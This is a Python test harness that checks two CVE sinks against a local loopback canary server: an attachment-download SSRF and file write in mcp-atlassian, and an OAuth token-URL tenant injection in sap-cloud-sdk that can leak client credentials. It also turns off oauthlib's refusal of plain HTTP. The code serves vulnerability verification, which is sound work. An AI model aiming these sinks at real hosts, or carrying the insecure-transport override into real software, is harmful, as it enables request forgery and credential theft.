#!/usr/bin/env python3
"""Reduced dynamic harness for the two pure-Python CVE targets.

This is not a full exploit of the products. It exercises the sink the CVE
names, with the real package version and a local canary:

* CVE-2026-27826/27825 (mcp-atlassian 0.16.1): the Confluence attachment
  download calls `self.confluence._session.get(url, stream=True)` and writes
  the body to a caller-supplied path. The harness makes that call against a
  canary and checks both the canary log and the written file.
* CVE-2026-89111 (sap-cloud-sdk 0.45.1): `tenant_subdomain` is substituted into
  the OAuth2 token URL. The harness calls the real transport with a controlled
  tenant and checks that the canary receives the token request, including the
  client credentials.

The full MCP header path and the BTP tenant auth flow are not reproduced; those
are the product wrappers around these sinks. The limit is stated in the result.

Run with a venv that has both packages:

    python3.13 -m venv /tmp/cve-venv
    /tmp/cve-venv/bin/pip install mcp-atlassian==0.16.1 sap-cloud-sdk==0.45.1
    /tmp/cve-venv/bin/python corpus/realworld/cve2026/dynamic_bench.py
"""
from __future__ import annotations

import json
import os
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

PORT = 18080
LOG = Path("/tmp/cve-canary.log")
OUT = Path("/tmp/cve-dynamic.json")

# oauthlib refuses plain HTTP token endpoints. The canary is loopback-only and
# this is a reduced local harness, so the test transport is allowed explicitly.
os.environ.setdefault("OAUTHLIB_INSECURE_TRANSPORT", "1")


class Canary(BaseHTTPRequestHandler):
    def _record(self, method: str, body: bytes = b"") -> None:
        line = json.dumps({
            "ts": time.time(), "method": method, "path": self.path,
            "authorization": self.headers.get("Authorization", "")[:200],
            "content_type": self.headers.get("Content-Type", ""),
            "body": body.decode("utf-8", "replace")[:500],
        }, sort_keys=True)
        with LOG.open("a", encoding="utf-8") as fh:
            fh.write(line + "\n")

    def do_GET(self):  # noqa: N802
        self._record("GET")
        if self.path == "/ssrf-proof":
            body = b"SSREFUSE-CVE-SSRF\n"
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):  # noqa: N802
        length = int(self.headers.get("Content-Length", "0") or 0)
        body = self.rfile.read(length) if length else b""
        self._record("POST", body)
        if self.path.endswith("/oauth/token"):
            payload = json.dumps({
                "access_token": "cve-canary-token",
                "token_type": "Bearer",
                "expires_in": 3600,
            }).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, *_args):
        pass


def start_canary() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("127.0.0.1", PORT), Canary)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def run_mcp() -> dict:
    from mcp_atlassian.confluence.attachments import AttachmentsMixin
    from mcp_atlassian.confluence.config import ConfluenceConfig

    config = ConfluenceConfig(
        url=f"http://127.0.0.1:{PORT}",
        auth_type="pat",
        personal_token="dummy-token",
        ssl_verify=False,
    )
    client = AttachmentsMixin(config=config)
    target = Path("/tmp/cve-mcp-download.bin")
    target.unlink(missing_ok=True)
    ok = client.download_attachment(
        f"http://127.0.0.1:{PORT}/ssrf-proof", str(target))
    return {
        "returned": ok,
        "file_written": target.exists(),
        "file_body": target.read_text(encoding="utf-8", errors="replace")
        if target.exists() else None,
    }


def run_sap() -> dict:
    from sap_cloud_sdk.agent_memory._http_transport import HttpTransport
    from sap_cloud_sdk.agent_memory.config import AgentMemoryConfig

    config = AgentMemoryConfig(
        base_url=f"http://127.0.0.1:{PORT}",
        token_url=f"http://127.0.0.1:{PORT}/provider/oauth/token",
        client_id="cve-client",
        client_secret="cve-secret",
        identityzone="provider",
    )
    transport = HttpTransport(config)
    session = transport._get_session("attacker")
    return {"session": type(session).__name__}


def main() -> int:
    LOG.write_text("", encoding="utf-8")
    server = start_canary()
    results = {}
    try:
        results["mcp_atlassian_0.16.1"] = run_mcp()
    except Exception as exc:  # noqa: BLE001
        results["mcp_atlassian_0.16.1"] = {"error": f"{type(exc).__name__}: {exc}"}
    try:
        results["sap_cloud_sdk_0.45.1"] = run_sap()
    except Exception as exc:  # noqa: BLE001
        results["sap_cloud_sdk_0.45.1"] = {"error": f"{type(exc).__name__}: {exc}"}
    finally:
        server.shutdown()

    canary = [
        json.loads(line) for line in LOG.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]
    result = {
        "harness": "reduced sink-level harness; product wrappers not reproduced",
        "results": results,
        "canary": canary,
    }
    OUT.write_text(json.dumps(result, indent=2), encoding="utf-8")
    print(json.dumps(result, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
